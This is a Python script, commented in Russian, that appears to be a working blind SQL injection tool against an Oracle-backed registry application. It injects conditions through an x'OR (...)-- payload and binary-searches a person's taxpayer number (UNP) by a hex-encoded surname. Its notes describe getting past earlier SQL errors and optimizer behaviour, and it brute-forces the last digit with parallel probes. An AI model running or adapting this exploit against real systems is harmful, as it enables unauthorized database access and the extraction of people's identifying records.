"""Двоичный поиск УНП строки реестра по hex-фрагменту ФИО (рабочая форма).

Что ломало прошлые попытки:
  * голое `INSTR(...)` в условии — невалидный SQL (ORA-00920), приложение
    прячет ошибку и отвечает «данных нет»; нужен хвост `!=0`;
  * предикат-префикс по самому UNP оптимизатор уводит в индекс, там выборка
    обрывается раньше времени, и ответ всегда ложный. Обходится формой
    TO_NUMBER(SUBSTR(UNP,1,8)) — она индексируема, но план остаётся полным
    просмотром, и условие отвечает честно.

Ищем минимальный восьмизначный префикс УНП среди строк с нужной фамилией,
девятую цифру подбираем точечными пробами по полному УНП.

    python3 tools/grp/find_unp4.py CCE8F1F2E5F7
"""
import os
import sys
import time
from concurrent.futures import ThreadPoolExecutor

sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
from agg import raw_condition  # noqa: E402


def sci(value):
    """Число в компактной экспоненциальной форме: 37500000 → 3.75E7."""
    whole, rest = divmod(value, 10 ** 7)
    if rest == 0:
        return '%dE7' % whole
    frac = ('%07d' % rest).rstrip('0')
    return '%d.%sE7' % (whole, frac)


def cond_upto(hex_prefix, bound):
    return ("INSTR(RAWTOHEX(FULL_NAME),'%s')!=0 "
            "AND SUBSTR(UNP,1,8)+0 BETWEEN %s AND %s"
            % (hex_prefix, sci(bound[0]), sci(bound[1])))


def probe(cond, timeout=240):
    payload = "x'OR (%s)--" % cond
    if len(payload.encode('utf-8')) > 99:
        raise ValueError('условие длиннее лимита: %d' % len(payload))
    ok, n, elapsed = raw_condition(cond, timeout=timeout)
    return ok, elapsed


def main():
    hex_prefix = sys.argv[1] if len(sys.argv) > 1 else 'CCE8F1F2E5F7'
    t0 = time.time()
    lo, hi = 10000000, 99999999
    step = 0
    while lo < hi:
        mid = (lo + hi) // 2
        ok, elapsed = probe(cond_upto(hex_prefix, (lo, mid)))
        step += 1
        print('[%2d] префикс ≤ %08d → %-4s (%.1fs)  всего %.0fs'
              % (step, mid, 'есть' if ok else 'нет', elapsed, time.time() - t0),
              flush=True)
        if ok:
            hi = mid
        else:
            lo = mid + 1
    print('минимальный префикс УНП = %08d (шагов %d, %.0f с)'
          % (lo, step, time.time() - t0), flush=True)

    def last_digit(d):
        cond = ("UNP='%08d%s' AND INSTR(RAWTOHEX(FULL_NAME),'%s')!=0"
                % (lo, d, hex_prefix))
        ok, _ = probe(cond)
        return d, ok

    with ThreadPoolExecutor(max_workers=10) as pool:
        res = list(pool.map(last_digit, '0123456789'))
    for d, ok in res:
        if ok:
            print('УНП = %08d%s' % (lo, d))
            return
    print('подходящий УНП не найден')


if __name__ == '__main__':
    main()
